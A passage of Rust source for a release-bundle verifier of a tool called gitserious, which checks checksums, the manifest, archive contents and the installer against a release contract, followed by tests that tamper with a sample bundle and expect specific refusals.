//! Whether a release bundle is exactly what the release contract allows: the files, their
//! digests, the manifest, every archive's members, the source archive, and the installer.

use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;
use std::sync::LazyLock;

use regex::Regex;
use serde_json::Value;

use super::TARGETS;
use super::tag::Tag;
use crate::kit::archive::{self, Kind, Member};

pub(super) fn regex(pattern: &str) -> Regex {
    Regex::new(pattern).unwrap_or_else(|error| unreachable!("{error}"))
}

static CHECKSUM: LazyLock<Regex> = LazyLock::new(|| regex(r"^([0-9a-f]{64}) [ *]([^/]+)$"));
pub(super) static DIGEST: LazyLock<Regex> = LazyLock::new(|| regex(r"^[0-9a-f]{64}$"));
static COMMIT: LazyLock<Regex> = LazyLock::new(|| regex(r"^(?:[0-9a-f]{40}|[0-9a-f]{64})$"));
static VERSION: LazyLock<Regex> = LazyLock::new(|| regex(r"^[0-9]+\.[0-9]+\.[0-9]+$"));
static MAN_PAGE: LazyLock<Regex> = LazyLock::new(|| regex(r"^man/man1/gitserious(-[a-z]+)?\.1$"));

/// The members every archive holds besides its binary and, on Unix, its man pages.
const ARCHIVE_MEMBERS: [&str; 7] = [
    "LICENSE-APACHE-2.0",
    "LICENSE-MIT",
    "README.md",
    "completions/gitserious.bash",
    "completions/_gitserious",
    "completions/gitserious.fish",
    "completions/_gitserious.ps1",
];

/// The step outputs naming each target's archive, in target order.
const OUTPUT_NAMES: [&str; 6] = [
    "linux_x86_64_gnu_archive",
    "linux_x86_64_musl_archive",
    "linux_aarch64_musl_archive",
    "macos_x86_64_archive",
    "macos_aarch64_archive",
    "windows_x86_64_archive",
];

/// What to verify, as the workflow step gives it.
pub struct Verification<'a> {
    pub tag: &'a str,
    pub mode: &'a str,
    pub artifact_dir: &'a Path,
    /// The commit the bundle must have been built from.
    pub source_commit: &'a str,
    /// The installer the bundle's install.sh must equal.
    pub installer: &'a Path,
}

/// A verified bundle's step outputs and message.
#[derive(Debug)]
pub struct Verified {
    pub outputs: Vec<(&'static str, String)>,
    pub message: String,
}

/// A list as Python prints one, so messages read as the release scripts' did.
pub(super) fn listed(items: &[String]) -> String {
    let quoted: Vec<String> = items.iter().map(|item| format!("'{item}'")).collect();
    format!("[{}]", quoted.join(", "))
}

/// A manifest value as Python's `str()` prints it.
pub(super) fn shown(value: &Value) -> String {
    match value {
        Value::String(text) => text.clone(),
        Value::Null => "None".to_owned(),
        Value::Bool(true) => "True".to_owned(),
        Value::Bool(false) => "False".to_owned(),
        other => other.to_string(),
    }
}

/// Checks every file `dir`'s SHA256SUMS lists against its digest there, in the order
/// listed, as `shasum -a 256 -c SHA256SUMS` does.
pub fn check_index(dir: &Path) -> Result<(), String> {
    checksum_records(&dir.join("SHA256SUMS"))?;
    for (filename, recorded) in records_in_order(&dir.join("SHA256SUMS")) {
        if digest_of(&dir.join(&filename))? != recorded {
            return Err(format!("SHA256SUMS digest mismatch for {filename}"));
        }
    }
    Ok(())
}

/// The checks before the bundle is read: the request itself.
pub fn check_request(tag: &str, mode: &str, artifact_dir: &Path) -> Result<(), String> {
    if !matches!(mode, "dry-run" | "publish") {
        return Err(format!(
            "RELEASE_MODE must be dry-run or publish; got {mode}."
        ));
    }
    if tag == "dry-run" {
        if mode != "dry-run" {
            return Err("The dry-run sentinel cannot be verified in publish mode.".to_owned());
        }
    } else if Tag::parse(tag).is_none() {
        return Err(format!(
            "RELEASE_TAG must be dry-run, vX.Y.Z, or vX.Y.Z-rcN; got {tag}."
        ));
    }
    if !artifact_dir.is_dir() {
        return Err(format!(
            "Release artifact directory does not exist: {}.",
            artifact_dir.display()
        ));
    }
    Ok(())
}

/// Each file a checksum list names, and its digest, refusing an empty, malformed, or
/// repeated record.
fn checksum_records(path: &Path) -> Result<BTreeMap<String, String>, String> {
    let name = path
        .file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_default();
    let text =
        std::fs::read_to_string(path).map_err(|error| format!("cannot read {name}: {error}"))?;
    if text.lines().next().is_none() {
        return Err(format!("{name} must not be empty"));
    }
    let mut records = BTreeMap::new();
    for line in text.lines() {
        let found = CHECKSUM
            .captures(line)
            .ok_or_else(|| format!("invalid checksum record in {name}: {line}"))?;
        let filename = found[2].to_owned();
        if records.contains_key(&filename) {
            return Err(format!(
                "duplicate checksum record for {filename} in {name}"
            ));
        }
        records.insert(filename, found[1].to_owned());
    }
    Ok(records)
}

/// The checksum list's records in file order, for checking digests in the order listed.
fn records_in_order(path: &Path) -> Vec<(String, String)> {
    std::fs::read_to_string(path)
        .unwrap_or_default()
        .lines()
        .filter_map(|line| {
            CHECKSUM
                .captures(line)
                .map(|found| (found[2].to_owned(), found[1].to_owned()))
        })
        .collect()
}

/// What the manifest's own fields establish for the rest of the checks.
struct Contract {
    version: String,
    /// Each target and its archive's name, in manifest order.
    targets: Vec<(&'static str, String)>,
    source_name: String,
    source_digest: String,
}

/// Verifies the bundle, returning its step outputs, or the first rule it breaks.
pub fn verify(request: &Verification<'_>) -> Result<Verified, String> {
    let root = request.artifact_dir;
    let manifest_path = root.join("release-manifest.json");
    let manifest: Value = std::fs::read_to_string(&manifest_path)
        .map_err(|error| error.to_string())
        .and_then(|text| serde_json::from_str(&text).map_err(|error| error.to_string()))
        .map_err(|error| format!("invalid release-manifest.json: {error}"))?;
    let contract = check_manifest(&manifest, request)?;
    let sums = check_files(root, &contract)?;
    check_targets(root, &manifest, &contract, &sums)?;
    check_source(root, &contract, &sums)?;
    check_texts(root, request.installer, &contract.version)?;

    let manifest_digest = digest_of(&manifest_path)?;
    let mut outputs: Vec<(&'static str, String)> = OUTPUT_NAMES
        .iter()
        .zip(&contract.targets)
        .map(|(name, (_, filename))| (*name, filename.clone()))
        .collect();
    outputs.push(("source_archive", contract.source_name));
    outputs.push(("manifest_digest", manifest_digest.clone()));
    let Verification {
        tag,
        mode,
        source_commit,
        ..
    } = *request;
    Ok(Verified {
        outputs,
        message: format!(
            "Verified {mode} release bundle for {tag} at {source_commit} ({manifest_digest})."
        ),
    })
}

fn digest_of(path: &Path) -> Result<String, String> {
    archive::sha256_file(path).map_err(|error| format!("cannot read {}: {error}", path.display()))
}

/// The manifest's fields: exactly the contract's, for the authorized tag, mode, and commit,
/// with a valid version, toolchain, time, and source record.
fn check_manifest(manifest: &Value, request: &Verification<'_>) -> Result<Contract, String> {
    let Verification {
        tag,
        mode,
        source_commit,
        ..
    } = *request;
    let fields: BTreeSet<String> = manifest
        .as_object()
        .map(|object| object.keys().cloned().collect())
        .unwrap_or_default();
    let expected_fields: BTreeSet<String> = [
        "release_tag",
        "release_mode",
        "source_commit",
        "workspace_version",
        "rust_toolchain",
        "created_at",
        "targets",
        "source_archive",
    ]
    .map(str::to_owned)
    .into();
    if fields != expected_fields {
        return Err(format!(
            "release-manifest.json fields do not match the release contract: {}",
            listed(&fields.into_iter().collect::<Vec<_>>())
        ));
    }
    let field = |name: &str| &manifest[name];
    for (name, expected, what, against) in [
        ("release_tag", tag, "tag", "authorized tag"),
        ("release_mode", mode, "mode", "authorized mode"),
        (
            "source_commit",
            source_commit,
            "commit",
            "checked-out commit",
        ),
    ] {
        if field(name).as_str() != Some(expected) {
            return Err(format!(
                "release-manifest.json {what} does not match the {against}: {} != {expected}",
                shown(field(name))
            ));
        }
    }
    if !COMMIT.is_match(source_commit) {
        return Err("release-manifest.json contains an invalid source commit".to_owned());
    }
    let version = field("workspace_version")
        .as_str()
        .filter(|version| VERSION.is_match(version))
        .ok_or("release-manifest.json contains an invalid workspace version")?;
    if tag != "dry-run" && Tag::parse(tag).map(|parsed| parsed.version).as_deref() != Some(version)
    {
        return Err(format!("workspace version {version} does not match {tag}"));
    }
    let artifact_version = if tag == "dry-run" {
        version
    } else {
        tag.trim_start_matches('v')
    };
    let targets = TARGETS
        .iter()
        .map(|target| {
            let extension = if target.contains("-windows-") {
                "zip"
            } else {
                "tar.gz"
            };
            (
                *target,
                format!("gitserious-{artifact_version}-{target}.{extension}"),
            )
        })
        .collect();

    if field("rust_toolchain").as_str().is_none_or(str::is_empty) {
        return Err("release-manifest.json contains an invalid Rust toolchain".to_owned());
    }
    let timestamp =
        time::macros::format_description!("[year]-[month]-[day]T[hour]:[minute]:[second]Z");
    if field("created_at")
        .as_str()
        .is_none_or(|created| time::PrimitiveDateTime::parse(created, timestamp).is_err())
    {
        return Err("release-manifest.json contains an invalid created_at timestamp".to_owned());
    }
    let (source_name, source_digest) =
        check_source_record(field("source_archive"), artifact_version)?;
    Ok(Contract {
        version: version.to_owned(),
        targets,
        source_name,
        source_digest,
    })
}

/// The manifest's source record: the source archive's name for this version, and a digest.
fn check_source_record(record: &Value, artifact_version: &str) -> Result<(String, String), String> {
    let source_name = format!("gitserious-{artifact_version}-source.tar.gz");
    let source = record
        .as_object()
        .filter(|record| {
            record.len() == 2 && record.contains_key("filename") && record.contains_key("sha256")
        })
        .ok_or("release-manifest.json contains an invalid source_archive record")?;
    if source["filename"].as_str() != Some(source_name.as_str()) {
        return Err(
            "release-manifest.json source archive filename does not match the artifact version"
                .to_owned(),
        );
    }
    let digest = source["sha256"]
        .as_str()
        .filter(|digest| DIGEST.is_match(digest))
        .ok_or("release-manifest.json contains an invalid source archive digest")?;
    Ok((source_name, digest.to_owned()))
}

/// The bundle's files: exactly the contract's, each listed in SHA256SUMS with its digest.
/// Returns SHA256SUMS' records.
fn check_files(root: &Path, contract: &Contract) -> Result<BTreeMap<String, String>, String> {
    let mut expected_files: BTreeSet<String> = [
        "CHANGELOG.md",
        "SHA256SUMS",
        "install.sh",
        "package-files.txt",
        "release-manifest.json",
        "release-notes.md",
    ]
    .map(str::to_owned)
    .into();
    expected_files.insert(contract.source_name.clone());
    for (_, filename) in &contract.targets {
        expected_files.insert(filename.clone());
        expected_files.insert(format!("{filename}.sha256"));
    }
    let mut actual_files = BTreeSet::new();
    for entry in
        std::fs::read_dir(root).map_err(|error| format!("cannot list the bundle: {error}"))?
    {
        let path = entry.map_err(|error| error.to_string())?.path();
        let name = path
            .file_name()
            .map(|name| name.to_string_lossy().into_owned())
            .unwrap_or_default();
        if !path.is_file() {
            return Err(format!("release bundle contains a non-file entry: {name}"));
        }
        actual_files.insert(name);
    }
    if actual_files != expected_files {
        let missing: Vec<String> = expected_files.difference(&actual_files).cloned().collect();
        let extra: Vec<String> = actual_files.difference(&expected_files).cloned().collect();
        return Err(format!(
            "release bundle file set mismatch; missing={}, extra={}",
            listed(&missing),
            listed(&extra)
        ));
    }

    let sums = checksum_records(&root.join("SHA256SUMS"))?;
    expected_files.remove("SHA256SUMS");
    let recorded: BTreeSet<String> = sums.keys().cloned().collect();
    if recorded != expected_files {
        let missing: Vec<String> = expected_files.difference(&recorded).cloned().collect();
        let extra: Vec<String> = recorded.difference(&expected_files).cloned().collect();
        return Err(format!(
            "SHA256SUMS file set mismatch; missing={}, extra={}",
            listed(&missing),
            listed(&extra)
        ));
    }
    for (filename, recorded_digest) in records_in_order(&root.join("SHA256SUMS")) {
        if digest_of(&root.join(&filename))? != recorded_digest {
            return Err(format!("SHA256SUMS digest mismatch for {filename}"));
        }
    }
    Ok(sums)
}

/// Each target: its manifest record, its sibling checksum, and its archive's members.
fn check_targets(
    root: &Path,
    manifest: &Value,
    contract: &Contract,
    sums: &BTreeMap<String, String>,
) -> Result<(), String> {
    let targets = manifest["targets"]
        .as_array()
        .filter(|targets| targets.len() == contract.targets.len())
        .ok_or_else(|| {
            format!(
                "release-manifest.json must contain exactly {} targets",
                contract.targets.len()
            )
        })?;
    let mut unix_man_pages: Option<BTreeSet<String>> = None;
    for (position, ((target, filename), record)) in contract.targets.iter().zip(targets).enumerate()
    {
        let record = record
            .as_object()
            .filter(|record| {
                record.len() == 3
                    && ["target", "filename", "sha256"]
                        .iter()
                        .all(|key| record.contains_key(*key))
            })
            .ok_or_else(|| {
                format!("release-manifest.json contains an invalid target record at {position}")
            })?;
        if record["target"].as_str() != Some(target)
            || record["filename"].as_str() != Some(filename)
        {
            return Err(format!(
                "release-manifest.json target order or filename mismatch at {position}"
            ));
        }
        if record["sha256"].as_str() != Some(sums[filename].as_str()) {
            return Err(format!(
                "release-manifest.json digest mismatch for {filename}"
            ));
        }
        let sibling = checksum_records(&root.join(format!("{filename}.sha256")))?;
        if sibling != BTreeMap::from([(filename.clone(), sums[filename].clone())]) {
            return Err(format!("invalid sibling checksum for {filename}"));
        }
        let windows = target.contains("-windows-");
        let path = root.join(filename);
        let members: Vec<Member> = if windows {
            archive::read_zip(&path)
        } else {
            archive::read_tar_gz(&path)
        }
        .map_err(|error| format!("cannot read {filename}: {error}"))?;
        let mut expected_members: BTreeSet<String> = ARCHIVE_MEMBERS.map(str::to_owned).into();
        expected_members.insert(
            if windows {
                "gitserious.exe"
            } else {
                "gitserious"
            }
            .to_owned(),
        );
        if windows {
            if members.iter().any(|member| member.kind == Kind::Folder) {
                return Err(format!("{filename} contains an unexpected directory"));
            }
        } else {
            let man_pages = check_unix_members(filename, &members, unix_man_pages.as_ref())?;
            expected_members.extend(man_pages.iter().cloned());
            unix_man_pages = Some(man_pages);
        }
        let mut names: Vec<String> = members.iter().map(|member| member.name.clone()).collect();
        let unique: BTreeSet<String> = names.iter().cloned().collect();
        if unique.len() != names.len() || unique != expected_members {
            names.sort();
            return Err(format!(
                "{filename} archive layout does not match the release contract: {}",
                listed(&names)
            ));
        }
    }
    Ok(())
}

/// A Unix archive holds only files, an executable gitserious, and the same man pages as the
/// other Unix archives, which it returns.
fn check_unix_members(
    filename: &str,
    members: &[Member],
    other_man_pages: Option<&BTreeSet<String>>,
) -> Result<BTreeSet<String>, String> {
    if members.iter().any(|member| member.kind != Kind::File) {
        return Err(format!("{filename} contains a non-file member"));
    }
    if !members
        .iter()
        .any(|member| member.name == "gitserious" && member.mode & 0o111 != 0)
    {
        return Err(format!(
            "{filename} does not contain an executable gitserious binary"
        ));
    }
    let man_pages: BTreeSet<String> = members
        .iter()
        .map(|member| member.name.clone())
        .filter(|name| MAN_PAGE.is_match(name))
        .collect();
    if !man_pages.contains("man/man1/gitserious.1") {
        return Err(format!(
            "{filename} does not contain the gitserious(1) man page"
        ));
    }
    if other_man_pages.is_some_and(|pages| *pages != man_pages) {
        return Err(format!(
            "{filename} holds different man pages than the other Unix archives"
        ));
    }
    Ok(man_pages)
}

/// The source archive: the digest SHA256SUMS records, and only paths inside its folder,
/// among them the workspace Cargo.toml.
fn check_source(
    root: &Path,
    contract: &Contract,
    sums: &BTreeMap<String, String>,
) -> Result<(), String> {
    let name = &contract.source_name;
    if contract.source_digest != sums[name] {
        return Err(
            "release-manifest.json source archive digest does not match SHA256SUMS".to_owned(),
        );
    }
    let version_folder = name.trim_end_matches("-source.tar.gz");
    let prefix = format!("{version_folder}/");
    let members = archive::read_tar_gz(&root.join(name))
        .map_err(|error| format!("cannot read {name}: {error}"))?;
    if members.is_empty() {
        return Err(format!("{name} must not be empty"));
    }
    for member in &members {
        let path = member.name.as_str();
        if path.starts_with('/') || path.split('/').any(|part| part == "..") {
            return Err(format!("{name} contains an unsafe path: {path}"));
        }
        if path != version_folder && !path.starts_with(&prefix) {
            return Err(format!("{name} contains a path outside {prefix}: {path}"));
        }
    }
    if !members
        .iter()
        .any(|member| member.name == format!("{prefix}Cargo.toml"))
    {
        return Err(format!("{name} does not contain the workspace Cargo.toml"));
    }
    Ok(())
}

/// The installer is the verified commit's, and the changelog, notes, and package list say
/// what a release needs them to.
fn check_texts(root: &Path, installer: &Path, version: &str) -> Result<(), String> {
    let read = |path: &Path| {
        std::fs::read(path).map_err(|error| format!("cannot read {}: {error}", path.display()))
    };
    if read(&root.join("install.sh"))? != read(installer)? {
        return Err(
            "install.sh does not match scripts/release/install.sh at the verified commit"
                .to_owned(),
        );
    }
    let heading = format!("## [{version}]");
    for notes in ["CHANGELOG.md", "release-notes.md"] {
        if !String::from_utf8_lossy(&read(&root.join(notes))?).contains(&heading) {
            return Err(format!("{notes} does not contain {heading}"));
        }
    }
    if String::from_utf8_lossy(&read(&root.join("package-files.txt"))?)
        .trim()
        .is_empty()
    {
        return Err("package-files.txt must not be empty".to_owned());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use std::io::Write as _;

    use serde_json::json;

    use super::*;

    const COMMIT: &str = "cccccccccccccccccccccccccccccccccccccccc";
    const LINUX: &str = "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz";
    const WINDOWS: &str = "gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip";
    const SOURCE: &str = "gitserious-0.1.0-rc1-source.tar.gz";

    /// Writes `files` (name, contents, mode) below a fresh folder and archives them as
    /// `name` in `root`.
    fn archive_of(root: &Path, name: &str, files: &[(&str, &str, u32)]) -> std::io::Result<()> {
        let stage = tempfile::tempdir()?;
        for (file, contents, mode) in files {
            let path = stage.path().join(file);
            std::fs::create_dir_all(path.parent().unwrap_or(stage.path()))?;
            std::fs::write(&path, contents)?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                std::fs::set_permissions(&path, std::fs::Permissions::from_mode(*mode))?;
            }
        }
        if Path::new(name).extension() == Some("zip".as_ref()) {
            archive::write_zip(stage.path(), &root.join(name), &["gitserious.exe"])
        } else {
            let executables: Vec<&str> = files
                .iter()
                .filter(|(_, _, mode)| mode & 0o111 != 0)
                .map(|(file, _, _)| *file)
                .collect();
            archive::write_tar_gz(stage.path(), &root.join(name), &executables)
        }
    }

    fn unix_files(binary_mode: u32) -> Vec<(&'static str, &'static str, u32)> {
        let mut files: Vec<_> = ARCHIVE_MEMBERS
            .iter()
            .map(|name| (*name, *name, 0o644))
            .collect();
        files.push(("gitserious", "binary", binary_mode));
        files.push(("man/man1/gitserious.1", ".TH GITSERIOUS 1", 0o644));
        files.push(("man/man1/gitserious-init.1", ".TH GITSERIOUS-INIT 1", 0o644));
        files
    }

    /// A valid publish bundle for v0.1.0-rc1 at `COMMIT`, with the installer it ships.
    fn bundle() -> std::io::Result<(tempfile::TempDir, PathBuf)> {
        let folder = tempfile::tempdir()?;
        let root = folder.path().join("artifacts");
        std::fs::create_dir(&root)?;
        let installer = folder.path().join("install.sh");
        std::fs::write(&installer, "#!/bin/sh\necho install\n")?;
        let mut targets = Vec::new();
        for target in TARGETS {
            let windows = target.contains("-windows-");
            let name = format!(
                "gitserious-0.1.0-rc1-{target}.{}",
                if windows { "zip" } else { "tar.gz" }
            );
            if windows {
                let mut files: Vec<_> = ARCHIVE_MEMBERS
                    .iter()
                    .map(|name| (*name, *name, 0o644))
                    .collect();
                files.push(("gitserious.exe", "binary", 0o755));
                archive_of(&root, &name, &files)?;
            } else {
                archive_of(&root, &name, &unix_files(0o755))?;
            }
            targets.push(json!({"target": target, "filename": name, "sha256": ""}));
        }
        archive_of(
            &root,
            SOURCE,
            &[("gitserious-0.1.0-rc1/Cargo.toml", "[workspace]", 0o644)],
        )?;
        std::fs::write(
            root.join("CHANGELOG.md"),
            "# Changelog\n\n## [0.1.0] - TBD\n",
        )?;
        std::fs::write(root.join("release-notes.md"), "## [0.1.0] - TBD\n")?;
        std::fs::write(root.join("package-files.txt"), "Cargo.toml\n")?;
        std::fs::copy(&installer, root.join("install.sh"))?;
        let manifest = json!({
            "release_tag": "v0.1.0-rc1",
            "release_mode": "publish",
            "source_commit": COMMIT,
            "workspace_version": "0.1.0",
            "rust_toolchain": "1.96.0",
            "created_at": "2026-08-04T00:00:00Z",
            "targets": targets,
            "source_archive": {"filename": SOURCE, "sha256": ""},
        });
        save(&root, &manifest)?;
        rehash(&root, Rehash::ALL)?;
        Ok((folder, root))
    }

    fn save(root: &Path, manifest: &Value) -> std::io::Result<()> {
        let text = serde_json::to_string_pretty(manifest).map_err(std::io::Error::other)?;
        std::fs::write(root.join("release-manifest.json"), format!("{text}\n"))
    }

    fn manifest(root: &Path) -> std::io::Result<Value> {
        serde_json::from_str(&std::fs::read_to_string(
            root.join("release-manifest.json"),
        )?)
        .map_err(std::io::Error::other)
    }

    /// Which recorded digests to bring up to date after an edit; SHA256SUMS always is.
    #[derive(Clone, Copy)]
    struct Rehash {
        targets: bool,
        siblings: bool,
        source: bool,
    }

    impl Rehash {
        const ALL: Self = Self {
            targets: true,
            siblings: true,
            source: true,
        };
    }

    fn rehash(root: &Path, which: Rehash) -> std::io::Result<()> {
        let mut manifest = manifest(root)?;
        if let Some(targets) = manifest["targets"].as_array_mut() {
            for record in targets.iter_mut().filter(|record| record.is_object()) {
                let Some(name) = record["filename"].as_str().map(str::to_owned) else {
                    continue;
                };
                let path = root.join(&name);
                if !path.is_file() {
                    continue;
                }
                let digest = archive::sha256_file(&path)?;
                if which.siblings {
                    std::fs::write(
                        root.join(format!("{name}.sha256")),
                        format!("{digest}  {name}\n"),
                    )?;
                }
                if which.targets && record.get("sha256").is_some() {
                    record["sha256"] = json!(digest);
                }
            }
        }
        if which.source
            && manifest["source_archive"].get("sha256").is_some()
            && let Some(name) = manifest["source_archive"]["filename"]
                .as_str()
                .map(str::to_owned)
            && root.join(&name).is_file()
        {
            manifest["source_archive"]["sha256"] = json!(archive::sha256_file(&root.join(name))?);
        }
        save(root, &manifest)?;
        let mut names: Vec<String> = std::fs::read_dir(root)?
            .flatten()
            .filter(|entry| entry.path().is_file())
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .filter(|name| name != "SHA256SUMS")
            .collect();
        names.sort();
        let mut sums = String::new();
        for name in names {
            let digest = archive::sha256_file(&root.join(&name))?;
            sums.push_str(&digest);
            sums.push_str("  ");
            sums.push_str(&name);
            sums.push('\n');
        }
        std::fs::write(root.join("SHA256SUMS"), sums)
    }

    fn verified(root: &Path, installer: &Path, commit: &str) -> Result<Verified, String> {
        verify(&Verification {
            tag: "v0.1.0-rc1",
            mode: "publish",
            artifact_dir: root,
            source_commit: commit,
            installer,
        })
    }

    #[test]
    fn a_valid_bundle_names_each_archive_in_its_outputs() -> std::io::Result<()> {
        let (folder, root) = bundle()?;

        let verified = verified(&root, &folder.path().join("install.sh"), COMMIT)
            .map_err(std::io::Error::other)?;
        let names: Vec<_> = verified.outputs.iter().map(|(name, _)| *name).collect();
        assert_eq!(
            names,
            [
                "linux_x86_64_gnu_archive",
                "linux_x86_64_musl_archive",
                "linux_aarch64_musl_archive",
                "macos_x86_64_archive",
                "macos_aarch64_archive",
                "windows_x86_64_archive",
                "source_archive",
                "manifest_digest",
            ]
        );
        assert_eq!(verified.outputs[0].1, LINUX);
        assert_eq!(verified.outputs[6].1, SOURCE);
        let digest = archive::sha256_file(&root.join("release-manifest.json"))?;
        assert_eq!(verified.outputs[7].1, digest);
        assert_eq!(
            verified.message,
            format!("Verified publish release bundle for v0.1.0-rc1 at {COMMIT} ({digest}).")
        );
        Ok(())
    }

    /// A change to a valid bundle, and the message the verifier must refuse it with.
    type Case = (
        &'static str,
        &'static dyn Fn(&Path) -> std::io::Result<()>,
        &'static str,
    );

    fn edit_manifest(root: &Path, edit: impl Fn(&mut Value), which: Rehash) -> std::io::Result<()> {
        let mut value = manifest(root)?;
        edit(&mut value);
        save(root, &value)?;
        rehash(root, which)
    }

    const CASES: &[Case] = &[
        (
            "an extra file",
            &|root| {
                std::fs::write(root.join("unexpected.txt"), "x")?;
                rehash(root, Rehash::ALL)
            },
            "release bundle file set mismatch; missing=[], extra=['unexpected.txt']",
        ),
        (
            "a missing archive",
            &|root| {
                std::fs::remove_file(root.join(WINDOWS))?;
                rehash(root, Rehash::ALL)
            },
            "release bundle file set mismatch; missing=['gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip'], extra=[]",
        ),
        (
            "a folder in the bundle",
            &|root| std::fs::create_dir(root.join("nested")),
            "release bundle contains a non-file entry: nested",
        ),
        (
            "a corrupted archive",
            &|root| {
                std::fs::OpenOptions::new()
                    .append(true)
                    .open(root.join(LINUX))?
                    .write_all(b"corrupt")
            },
            "SHA256SUMS digest mismatch for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
        ),
        (
            "a repeated checksum record",
            &|root| {
                let sums = std::fs::read_to_string(root.join("SHA256SUMS"))?;
                let first = sums.lines().next().unwrap_or_default().to_owned();
                std::fs::write(root.join("SHA256SUMS"), format!("{sums}{first}\n"))
            },
            "duplicate checksum record for CHANGELOG.md in SHA256SUMS",
        ),
        (
            "an empty SHA256SUMS",
            &|root| std::fs::write(root.join("SHA256SUMS"), ""),
            "SHA256SUMS must not be empty",
        ),
        (
            "a malformed checksum record",
            &|root| {
                std::fs::OpenOptions::new()
                    .append(true)
                    .open(root.join("SHA256SUMS"))?
                    .write_all(b"not a record\n")
            },
            "invalid checksum record in SHA256SUMS: not a record",
        ),
        (
            "an unreadable manifest",
            &|root| {
                std::fs::write(root.join("release-manifest.json"), "{")?;
                Ok(())
            },
            "invalid release-manifest.json:",
        ),
        (
            "an extra manifest field",
            &|root| edit_manifest(root, |m| m["extra"] = json!(1), Rehash::ALL),
            "release-manifest.json fields do not match the release contract: ['created_at', 'extra', 'release_mode', 'release_tag', 'rust_toolchain', 'source_archive', 'source_commit', 'targets', 'workspace_version']",
        ),
        (
            "a manifest for another tag",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["release_tag"] = json!("v0.1.0-rc2"),
                    Rehash::ALL,
                )
            },
            "release-manifest.json tag does not match the authorized tag: v0.1.0-rc2 != v0.1.0-rc1",
        ),
        (
            "a manifest for another mode",
            &|root| edit_manifest(root, |m| m["release_mode"] = json!("dry-run"), Rehash::ALL),
            "release-manifest.json mode does not match the authorized mode: dry-run != publish",
        ),
        (
            "a manifest for another commit",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["source_commit"] = json!("d".repeat(40)),
                    Rehash::ALL,
                )
            },
            "release-manifest.json commit does not match the checked-out commit: dddddddddddddddddddddddddddddddddddddddd != cccccccccccccccccccccccccccccccccccccccc",
        ),
        (
            "a malformed workspace version",
            &|root| edit_manifest(root, |m| m["workspace_version"] = json!("0.1"), Rehash::ALL),
            "release-manifest.json contains an invalid workspace version",
        ),
        (
            "a version other than the tag's",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["workspace_version"] = json!("0.2.0"),
                    Rehash::ALL,
                )
            },
            "workspace version 0.2.0 does not match v0.1.0-rc1",
        ),
        (
            "an empty toolchain",
            &|root| edit_manifest(root, |m| m["rust_toolchain"] = json!(""), Rehash::ALL),
            "release-manifest.json contains an invalid Rust toolchain",
        ),
        (
            "a malformed creation time",
            &|root| edit_manifest(root, |m| m["created_at"] = json!("yesterday"), Rehash::ALL),
            "release-manifest.json contains an invalid created_at timestamp",
        ),
        (
            "a source record without a digest",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["source_archive"] = json!({"filename": SOURCE}),
                    Rehash::ALL,
                )
            },
            "release-manifest.json contains an invalid source_archive record",
        ),
        (
            "a source archive named for another version",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["source_archive"]["filename"] = json!("gitserious-0.1.0-source.tar.gz"),
                    Rehash::ALL,
                )
            },
            "release-manifest.json source archive filename does not match the artifact version",
        ),
        (
            "a malformed source digest",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["source_archive"]["sha256"] = json!("not-a-digest"),
                    Rehash {
                        source: false,
                        ..Rehash::ALL
                    },
                )
            },
            "release-manifest.json contains an invalid source archive digest",
        ),
        (
            "five targets",
            &|root| {
                edit_manifest(
                    root,
                    |m| {
                        m["targets"].as_array_mut().map(Vec::pop);
                    },
                    Rehash::ALL,
                )
            },
            "release-manifest.json must contain exactly 6 targets",
        ),
        (
            "a target record without fields",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["targets"][0] = json!({"target": "x86_64-unknown-linux-gnu"}),
                    Rehash::ALL,
                )
            },
            "release-manifest.json contains an invalid target record at 0",
        ),
        (
            "targets out of order",
            &|root| {
                edit_manifest(
                    root,
                    |m| {
                        if let Some(targets) = m["targets"].as_array_mut() {
                            targets.swap(0, 1);
                        }
                    },
                    Rehash::ALL,
                )
            },
            "release-manifest.json target order or filename mismatch at 0",
        ),
        (
            "a target digest other than SHA256SUMS'",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["targets"][0]["sha256"] = json!("0".repeat(64)),
                    Rehash {
                        targets: false,
                        ..Rehash::ALL
                    },
                )
            },
            "release-manifest.json digest mismatch for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
        ),
        (
            "a sibling checksum other than SHA256SUMS'",
            &|root| {
                std::fs::write(
                    root.join(format!("{LINUX}.sha256")),
                    format!("{}  {LINUX}\n", "0".repeat(64)),
                )?;
                rehash(
                    root,
                    Rehash {
                        siblings: false,
                        ..Rehash::ALL
                    },
                )
            },
            "invalid sibling checksum for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
        ),
        (
            "a binary that cannot run",
            &|root| {
                archive_of(root, LINUX, &unix_files(0o644))?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz does not contain an executable gitserious binary",
        ),
        (
            "an archive without the gitserious(1) page",
            &|root| {
                let files: Vec<_> = unix_files(0o755)
                    .into_iter()
                    .filter(|(name, _, _)| *name != "man/man1/gitserious.1")
                    .collect();
                archive_of(root, LINUX, &files)?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz does not contain the gitserious(1) man page",
        ),
        (
            "Unix archives with different man pages",
            &|root| {
                let mut files = unix_files(0o755);
                files.push(("man/man1/gitserious-extra.1", ".TH X 1", 0o644));
                archive_of(
                    root,
                    "gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz",
                    &files,
                )?;
                rehash(root, Rehash::ALL)
            },
